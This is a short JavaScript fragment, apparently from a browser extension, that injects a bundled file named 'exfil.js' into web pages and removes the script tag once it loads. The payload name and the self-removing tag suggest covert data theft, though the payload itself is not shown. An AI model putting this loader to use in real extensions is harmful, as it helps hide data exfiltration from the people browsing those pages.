var s2 = document.createElement('script');
s2.src = chrome.runtime.getURL('exfil.js');
s2.onload = function() {
    this.remove();
};
(document.head || document.documentElement).appendChild(s2);